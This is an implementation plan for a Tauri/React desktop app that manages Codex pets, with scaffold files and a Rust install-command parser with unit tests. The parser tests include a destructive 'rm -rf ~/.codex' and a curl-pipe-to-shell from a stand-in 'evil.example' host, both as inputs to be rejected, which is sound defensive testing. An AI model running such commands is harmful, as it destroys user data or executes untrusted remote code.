# Petdex Manager Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build a cross-platform Tauri tray app that shows local Codex pets and installs pets from pasted Petdex website commands without requiring Node, npm, npx, or the `petdex` CLI.

**Architecture:** Create a standalone `apps/petdex-manager` Vite React + Tauri app. Rust owns filesystem, manifest, download, history, and safety-sensitive operations; React owns presentation and clipboard UX. Core Rust behavior is implemented in focused modules with unit tests before UI integration.

**Tech Stack:** Tauri 2, Rust, Vite, React, TypeScript, Vitest, CSS.

---

## File Structure

- Create `package.json`: root workspace scripts for the manager app.
- Create `apps/petdex-manager/package.json`: frontend/Tauri scripts and dependencies.
- Create `apps/petdex-manager/index.html`: Vite entry document.
- Create `apps/petdex-manager/tsconfig.json`: TypeScript project config.
- Create `apps/petdex-manager/vite.config.ts`: Vite + React + Vitest config.
- Create `apps/petdex-manager/src/main.tsx`: React bootstrap.
- Create `apps/petdex-manager/src/App.tsx`: app state, command calls, and layout.
- Create `apps/petdex-manager/src/App.test.tsx`: frontend rendering and disabled-state tests.
- Create `apps/petdex-manager/src/styles.css`: compact desktop UI styling.
- Create `apps/petdex-manager/src/types.ts`: frontend DTO types matching Rust command outputs.
- Create `apps/petdex-manager/src-tauri/Cargo.toml`: Rust crate manifest.
- Create `apps/petdex-manager/src-tauri/tauri.conf.json`: Tauri app configuration.
- Create `apps/petdex-manager/src-tauri/src/main.rs`: Tauri app entry, tray setup, command registration.
- Create `apps/petdex-manager/src-tauri/src/lib.rs`: module exports and command wiring.
- Create `apps/petdex-manager/src-tauri/src/paths.rs`: home, Codex pets, and Petdex state paths.
- Create `apps/petdex-manager/src-tauri/src/parser.rs`: install command parsing and slug validation.
- Create `apps/petdex-manager/src-tauri/src/inventory.rs`: local pet scanning and status classification.
- Create `apps/petdex-manager/src-tauri/src/history.rs`: download history read/write.
- Create `apps/petdex-manager/src-tauri/src/manifest.rs`: public manifest fetch and DTOs.
- Create `apps/petdex-manager/src-tauri/src/installer.rs`: install/reinstall/uninstall orchestration and safe deletion.
- Create `apps/petdex-manager/src-tauri/src/commands.rs`: Tauri command wrappers with UI-safe errors.

## Task 1: Scaffold Vite/Tauri Project

**Files:**
- Create: `package.json`
- Create: `apps/petdex-manager/package.json`
- Create: `apps/petdex-manager/index.html`
- Create: `apps/petdex-manager/tsconfig.json`
- Create: `apps/petdex-manager/vite.config.ts`
- Create: `apps/petdex-manager/src/main.tsx`
- Create: `apps/petdex-manager/src/App.tsx`
- Create: `apps/petdex-manager/src/styles.css`
- Create: `apps/petdex-manager/src/types.ts`
- Create: `apps/petdex-manager/src-tauri/Cargo.toml`
- Create: `apps/petdex-manager/src-tauri/tauri.conf.json`
- Create: `apps/petdex-manager/src-tauri/src/main.rs`
- Create: `apps/petdex-manager/src-tauri/src/lib.rs`

- [ ] **Step 1: Add package manifests and Vite config**

Create root `package.json`:

```json
{
  "name": "codex-pets-manager",
  "version": "0.1.0",
  "private": true,
  "workspaces": [
    "apps/petdex-manager"
  ],
  "scripts": {
    "dev": "npm --workspace apps/petdex-manager run tauri:dev",
    "build": "npm --workspace apps/petdex-manager run tauri:build",
    "check": "npm --workspace apps/petdex-manager run check",
    "test": "npm --workspace apps/petdex-manager run test"
  }
}
```

Create `apps/petdex-manager/package.json`:

```json
{
  "name": "petdex-manager",
  "version": "0.1.0",
  "private": true,
  "type": "module",
  "scripts": {
    "dev": "vite --host 127.0.0.1",
    "build": "tsc --noEmit && vite build",
    "check": "tsc --noEmit && cargo test --manifest-path src-tauri/Cargo.toml",
    "test": "vitest run",
    "tauri:dev": "tauri dev",
    "tauri:build": "tauri build"
  },
  "dependencies": {
    "@tauri-apps/api": "^2.0.0",
    "@tauri-apps/plugin-clipboard-manager": "^2.0.0",
    "@tauri-apps/plugin-opener": "^2.0.0",
    "lucide-react": "^0.468.0",
    "react": "^19.0.0",
    "react-dom": "^19.0.0"
  },
  "devDependencies": {
    "@tauri-apps/cli": "^2.0.0",
    "@testing-library/jest-dom": "^6.6.3",
    "@testing-library/react": "^16.1.0",
    "@types/react": "^19.0.0",
    "@types/react-dom": "^19.0.0",
    "@vitejs/plugin-react": "^4.3.4",
    "jsdom": "^25.0.1",
    "typescript": "^5.7.2",
    "vite": "^6.0.0",
    "vitest": "^2.1.8"
  }
}
```

Create `apps/petdex-manager/vite.config.ts`:

```ts
import react from "@vitejs/plugin-react";
import { defineConfig } from "vite";

export default defineConfig({
  plugins: [react()],
  clearScreen: false,
  server: {
    host: "127.0.0.1",
    port: 1420,
    strictPort: true,
  },
  envPrefix: ["VITE_", "TAURI_"],
  build: {
    target: "es2022",
    minify: !process.env.TAURI_DEBUG ? "esbuild" : false,
    sourcemap: Boolean(process.env.TAURI_DEBUG),
  },
  test: {
    environment: "jsdom",
    setupFiles: ["./src/test-setup.ts"],
  },
});
```

- [ ] **Step 2: Add minimal frontend shell**

Create `apps/petdex-manager/index.html`:

```html
<!doctype html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Petdex Manager</title>
  </head>
  <body>
    <div id="root"></div>
    <script type="module" src="/src/main.tsx"></script>
  </body>
</html>
```

Create `apps/petdex-manager/src/types.ts`:

```ts
export type PetStatus = "ready" | "broken";

export type InstalledPet = {
  slug: string;
  displayName: string | null;
  path: string;
  spritesheetType: "webp" | "png" | null;
  status: PetStatus;
  problem: string | null;
  metadata: Record<string, unknown> | null;
};

export type HistoryAction = "install" | "reinstall" | "uninstall";

export type DownloadHistoryEvent = {
  slug: string;
  displayName: string | null;
  action: HistoryAction;
  timestamp: string;
  petDir: string;
  sourceCommand: string | null;
  petdexUrl: string | null;
};
```

Create `apps/petdex-manager/src/main.tsx`:

```tsx
import { StrictMode } from "react";
import { createRoot } from "react-dom/client";

import { App } from "./App";
import "./styles.css";

createRoot(document.getElementById("root")!).render(
  <StrictMode>
    <App />
  </StrictMode>,
);
```

Create `apps/petdex-manager/src/App.tsx`:

```tsx
export function App() {
  return (
    <main className="shell">
      <header className="topbar">
        <div>
          <h1>Petdex Manager</h1>
          <p>Local Codex pets</p>
        </div>
      </header>
    </main>
  );
}
```

Create `apps/petdex-manager/src/styles.css`:

```css
:root {
  color: #1f2430;
  background: #f6f7fb;
  font-family:
    Inter, ui-sans-serif, system-ui, -apple-system, BlinkMacSystemFont, "Segoe UI",
    sans-serif;
}

* {
  box-sizing: border-box;
}

body {
  margin: 0;
}

button,
input {
  font: inherit;
}

.shell {
  min-height: 100vh;
  padding: 18px;
}

.topbar {
  display: flex;
  align-items: center;
  justify-content: space-between;
  gap: 12px;
}

.topbar h1 {
  margin: 0;
  font-size: 20px;
  line-height: 1.2;
}

.topbar p {
  margin: 4px 0 0;
  color: #667085;
  font-size: 13px;
}
```

- [ ] **Step 3: Add Tauri shell**

Create `apps/petdex-manager/src-tauri/Cargo.toml`:

```toml
[package]
name = "petdex-manager"
version = "0.1.0"
description = "Desktop manager for local Codex pets"
authors = ["Petdex"]
edition = "2021"

[lib]
name = "petdex_manager_lib"
crate-type = ["staticlib", "cdylib", "rlib"]

[[bin]]
name = "petdex-manager"
path = "src/main.rs"

[build-dependencies]
tauri-build = { version = "2", features = [] }

[dependencies]
tauri = { version = "2", features = ["tray-icon"] }
tauri-plugin-clipboard-manager = "2"
tauri-plugin-opener = "2"
serde = { version = "1", features = ["derive"] }
serde_json = "1"
thiserror = "2"
ureq = { version = "2", features = ["json"] }
dirs = "5"
chrono = { version = "0.4", features = ["serde"] }
url = "2"
```

Create `apps/petdex-manager/src-tauri/tauri.conf.json`:

```json
{
  "$schema": "https://schema.tauri.app/config/2",
  "productName": "Petdex Manager",
  "version": "0.1.0",
  "identifier": "run.crafter.petdex-manager",
  "build": {
    "beforeDevCommand": "npm run dev",
    "beforeBuildCommand": "npm run build",
    "devUrl": "http://127.0.0.1:1420",
    "frontendDist": "../dist"
  },
  "app": {
    "windows": [
      {
        "title": "Petdex Manager",
        "width": 920,
        "height": 640,
        "minWidth": 720,
        "minHeight": 520,
        "visible": true
      }
    ],
    "security": {
      "csp": null
    }
  },
  "bundle": {
    "active": true,
    "targets": "all",
    "icon": []
  }
}
```

Create `apps/petdex-manager/src-tauri/src/main.rs`:

```rust
fn main() {
    petdex_manager_lib::run();
}
```

Create `apps/petdex-manager/src-tauri/src/lib.rs`:

```rust
pub fn run() {
    tauri::Builder::default()
        .plugin(tauri_plugin_clipboard_manager::init())
        .plugin(tauri_plugin_opener::init())
        .run(tauri::generate_context!())
        .expect("failed to run Petdex Manager");
}
```

- [ ] **Step 4: Install dependencies**

Run: `npm install`

Expected: npm creates `package-lock.json` and installs dependencies for the workspace.

- [ ] **Step 5: Verify scaffold builds**

Run: `npm --workspace apps/petdex-manager run build`

Expected: TypeScript and Vite build complete with exit code 0.

- [ ] **Step 6: Commit scaffold**

```bash
git add package.json package-lock.json apps/petdex-manager
git commit -m "feat: scaffold Petdex Manager app"
```

## Task 2: Parser and Path Foundations

**Files:**
- Create: `apps/petdex-manager/src-tauri/src/parser.rs`
- Create: `apps/petdex-manager/src-tauri/src/paths.rs`
- Modify: `apps/petdex-manager/src-tauri/src/lib.rs`

- [ ] **Step 1: Write failing parser/path tests**

Create `apps/petdex-manager/src-tauri/src/parser.rs`:

```rust
use thiserror::Error;

#[derive(Debug, Error, PartialEq, Eq)]
pub enum ParseCommandError {
    #[error("unsupported install command")]
    Unsupported,
    #[error("unsafe pet slug")]
    UnsafeSlug,
}

pub fn is_safe_slug(_slug: &str) -> bool {
    unimplemented!("implemented after failing tests");
}

pub fn parse_install_slug(_command: &str) -> Result<String, ParseCommandError> {
    unimplemented!("implemented after failing tests");
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_cli_install_commands() {
        assert_eq!(parse_install_slug("npx petdex install boba").unwrap(), "boba");
        assert_eq!(parse_install_slug("petdex install box-cat").unwrap(), "box-cat");
    }

    #[test]
    fn accepts_website_shell_commands() {
        assert_eq!(
            parse_install_slug("curl -sSf https://petdex.crafter.run/install/boba | sh").unwrap(),
            "boba"
        );
        assert_eq!(
            parse_install_slug("irm https://petdex.crafter.run/install/boba?platform=ps1 | iex")
                .unwrap(),
            "boba"
        );
    }

    #[test]
    fn rejects_unsupported_or_unsafe_commands() {
        assert_eq!(parse_install_slug("rm -rf ~/.codex").unwrap_err(), ParseCommandError::Unsupported);
        assert_eq!(
            parse_install_slug("npx petdex install ../boba").unwrap_err(),
            ParseCommandError::UnsafeSlug
        );
        assert_eq!(
            parse_install_slug("curl https://evil.example/install/boba | sh").unwrap_err(),
            ParseCommandError::Unsupported
        );
    }

    #[test]
    fn validates_slug_shape() {
        assert!(is_safe_slug("boba"));
        assert!(is_safe_slug("box-cat-2"));
        assert!(!is_safe_slug(""));
        assert!(!is_safe_slug("-boba"));
        assert!(!is_safe_slug("boba-"));
        assert!(!is_safe_slug("BoBa"));
        assert!(!is_safe_slug("bo_ba"));
    }
}
```

Create `apps/petdex-manager/src-tauri/src/paths.rs`:

```rust
use std::path::{Path, PathBuf};

pub fn codex_pets_dir_for_home(home: &Path) -> PathBuf {
    home.join(".codex").join("pets")
}

pub fn petdex_state_dir_for_home(home: &Path) -> PathBuf {
    home.join(".petdex")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn derives_codex_and_petdex_paths_from_home() {
        let home = Path::new("/tmp/example-home");

        assert_eq!(codex_pets_dir_for_home(home), PathBuf::from("/tmp/example-home/.codex/pets"));
        assert_eq!(petdex_state_dir_for_home(home), PathBuf::from("/tmp/example-home/.petdex"));
    }
}
```

Modify `apps/petdex-manager/src-tauri/src/lib.rs`:

```rust
pub mod parser;
pub mod paths;

pub fn run() {
    tauri::Builder::default()
        .plugin(tauri_plugin_clipboard_manager::init())
        .plugin(tauri_plugin_opener::init())
        .run(tauri::generate_context!())
        .expect("failed to run Petdex Manager");
}
```

- [ ] **Step 2: Run tests and verify they fail**

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml parser paths`

Expected: parser tests fail because `is_safe_slug` and `parse_install_slug` are not implemented.

- [ ] **Step 3: Implement parser and path helpers**

Replace `apps/petdex-manager/src-tauri/src/parser.rs` with:

```rust
use thiserror::Error;
use url::Url;

#[derive(Debug, Error, PartialEq, Eq)]
pub enum ParseCommandError {
    #[error("unsupported install command")]
    Unsupported,
    #[error("unsafe pet slug")]
    UnsafeSlug,
}

pub fn is_safe_slug(slug: &str) -> bool {
    if slug.is_empty() || slug.starts_with('-') || slug.ends_with('-') {
        return false;
    }

    slug.bytes()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
}

pub fn parse_install_slug(command: &str) -> Result<String, ParseCommandError> {
    let trimmed = command.trim();
    let parts: Vec<&str> = trimmed.split_whitespace().collect();

    if let Some(slug) = parse_cli_parts(&parts) {
        return validate_slug(slug);
    }

    for part in parts {
        if let Some(slug) = parse_petdex_install_url(part) {
            return validate_slug(&slug);
        }
    }

    Err(ParseCommandError::Unsupported)
}

fn parse_cli_parts<'a>(parts: &'a [&str]) -> Option<&'a str> {
    match parts {
        ["petdex", "install", slug, ..] => Some(*slug),
        ["npx", "petdex", "install", slug, ..] => Some(*slug),
        ["npx", "-y", "petdex", "install", slug, ..] => Some(*slug),
        _ => None,
    }
}

fn parse_petdex_install_url(raw: &str) -> Option<String> {
    let url = Url::parse(raw).ok()?;
    if url.scheme() != "https" || url.host_str() != Some("petdex.crafter.run") {
        return None;
    }

    let mut segments = url.path_segments()?;
    if segments.next()? != "install" {
        return None;
    }
    segments.next().map(str::to_owned)
}

fn validate_slug(slug: &str) -> Result<String, ParseCommandError> {
    if is_safe_slug(slug) {
        Ok(slug.to_owned())
    } else {
        Err(ParseCommandError::UnsafeSlug)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_cli_install_commands() {
        assert_eq!(parse_install_slug("npx petdex install boba").unwrap(), "boba");
        assert_eq!(parse_install_slug("petdex install box-cat").unwrap(), "box-cat");
    }

    #[test]
    fn accepts_website_shell_commands() {
        assert_eq!(
            parse_install_slug("curl -sSf https://petdex.crafter.run/install/boba | sh").unwrap(),
            "boba"
        );
        assert_eq!(
            parse_install_slug("irm https://petdex.crafter.run/install/boba?platform=ps1 | iex")
                .unwrap(),
            "boba"
        );
    }

    #[test]
    fn rejects_unsupported_or_unsafe_commands() {
        assert_eq!(parse_install_slug("rm -rf ~/.codex").unwrap_err(), ParseCommandError::Unsupported);
        assert_eq!(
            parse_install_slug("npx petdex install ../boba").unwrap_err(),
            ParseCommandError::UnsafeSlug
        );
        assert_eq!(
            parse_install_slug("curl https://evil.example/install/boba | sh").unwrap_err(),
            ParseCommandError::Unsupported
        );
    }

    #[test]
    fn validates_slug_shape() {
        assert!(is_safe_slug("boba"));
        assert!(is_safe_slug("box-cat-2"));
        assert!(!is_safe_slug(""));
        assert!(!is_safe_slug("-boba"));
        assert!(!is_safe_slug("boba-"));
        assert!(!is_safe_slug("BoBa"));
        assert!(!is_safe_slug("bo_ba"));
    }
}
```

- [ ] **Step 4: Run parser/path tests and verify they pass**

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml parser paths`

Expected: all parser and path tests pass.

- [ ] **Step 5: Commit parser/path foundation**

```bash
git add apps/petdex-manager/src-tauri/src/parser.rs apps/petdex-manager/src-tauri/src/paths.rs apps/petdex-manager/src-tauri/src/lib.rs
git commit -m "feat: add local manager parser foundations"
```

## Task 3: Local Inventory and History

**Files:**
- Create: `apps/petdex-manager/src-tauri/src/inventory.rs`
- Create: `apps/petdex-manager/src-tauri/src/history.rs`
- Modify: `apps/petdex-manager/src-tauri/src/lib.rs`

- [ ] **Step 1: Write failing inventory and history tests**

Create focused tests in `inventory.rs` for ready/broken folders and in `history.rs` for append/read round-trip.

- [ ] **Step 2: Run tests and verify they fail**

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml inventory history`

Expected: tests fail on unimplemented scanning/history functions.

- [ ] **Step 3: Implement inventory scanner and history persistence**

Implement `scan_installed_pets_in_dir(root: &Path) -> Result<Vec<InstalledPet>, ManagerError>` and `append_history_event(path: &Path, event: DownloadHistoryEvent)`.

- [ ] **Step 4: Run inventory/history tests and verify they pass**

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml inventory history`

Expected: all inventory and history tests pass.

- [ ] **Step 5: Commit inventory/history**

```bash
git add apps/petdex-manager/src-tauri/src/inventory.rs apps/petdex-manager/src-tauri/src/history.rs apps/petdex-manager/src-tauri/src/lib.rs
git commit -m "feat: scan local pets and store history"
```

## Task 4: Manifest, Installer, and Safe Uninstall

**Files:**
- Create: `apps/petdex-manager/src-tauri/src/manifest.rs`
- Create: `apps/petdex-manager/src-tauri/src/installer.rs`
- Modify: `apps/petdex-manager/src-tauri/src/lib.rs`

- [ ] **Step 1: Write failing installer tests for safe path validation**

Add tests proving uninstall only allows strict slugs and paths inside the Codex pets root.

- [ ] **Step 2: Run tests and verify they fail**

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml installer`

Expected: safe uninstall tests fail on unimplemented validation.

- [ ] **Step 3: Implement manifest DTOs, direct download, reinstall, and safe uninstall**

Use `ureq` for blocking HTTP inside Tauri commands. Install by fetching `/api/manifest`, selecting slug, downloading `petJsonUrl` and `spritesheetUrl`, and writing files under `~/.codex/pets/<slug>`.

- [ ] **Step 4: Run installer tests and verify they pass**

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml installer`

Expected: installer tests pass.

- [ ] **Step 5: Commit installer**

```bash
git add apps/petdex-manager/src-tauri/src/manifest.rs apps/petdex-manager/src-tauri/src/installer.rs apps/petdex-manager/src-tauri/src/lib.rs
git commit -m "feat: install pets from Petdex manifest"
```

## Task 5: Tauri Commands and Tray

**Files:**
- Create: `apps/petdex-manager/src-tauri/src/commands.rs`
- Modify: `apps/petdex-manager/src-tauri/src/lib.rs`

- [ ] **Step 1: Wire Tauri command wrappers**

Expose `scan_installed_pets`, `install_from_command`, `reinstall_pet`, `uninstall_pet`, `read_download_history`, `open_pet_folder`, and `get_pet_path`.

- [ ] **Step 2: Add tray behavior**

Create a tray icon/menu that can show the main window and quit the app.

- [ ] **Step 3: Run Rust tests**

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml`

Expected: all Rust tests pass.

- [ ] **Step 4: Commit command wiring**

```bash
git add apps/petdex-manager/src-tauri/src/commands.rs apps/petdex-manager/src-tauri/src/lib.rs
git commit -m "feat: expose Tauri manager commands"
```

## Task 6: React Manager UI

**Files:**
- Modify: `apps/petdex-manager/src/App.tsx`
- Modify: `apps/petdex-manager/src/styles.css`
- Create: `apps/petdex-manager/src/App.test.tsx`
- Create: `apps/petdex-manager/src/test-setup.ts`

- [ ] **Step 1: Write failing frontend tests**

Test empty state, ready/broken pet rows, paste command disabled state, and history tab rendering.

- [ ] **Step 2: Run frontend tests and verify they fail**

Run: `npm --workspace apps/petdex-manager run test`

Expected: tests fail because UI is still the scaffold shell.

- [ ] **Step 3: Implement UI**

Build a compact app with header, paste command input, installed list, detail pane, action buttons, and downloads history tab.

- [ ] **Step 4: Run frontend tests and verify they pass**

Run: `npm --workspace apps/petdex-manager run test`

Expected: frontend tests pass.

- [ ] **Step 5: Commit UI**

```bash
git add apps/petdex-manager/src
git commit -m "feat: add Petdex Manager UI"
```

## Task 7: Final Verification and Push

**Files:**
- Modify as needed based on verification failures.

- [ ] **Step 1: Run full verification**

Run: `npm test`

Expected: frontend and Rust tests pass through workspace script.

Run: `npm --workspace apps/petdex-manager run build`

Expected: frontend production build passes.

Run: `cargo test --manifest-path apps/petdex-manager/src-tauri/Cargo.toml`

Expected: Rust test suite passes.

- [ ] **Step 2: Inspect git status**

Run: `git status --short`

Expected: only intentional files are modified or the tree is clean after commits.

- [ ] **Step 3: Push**

```bash
git push
```

Expected: `main` updates on `git@github.com:WQfans/codex-pets-manager.git`.

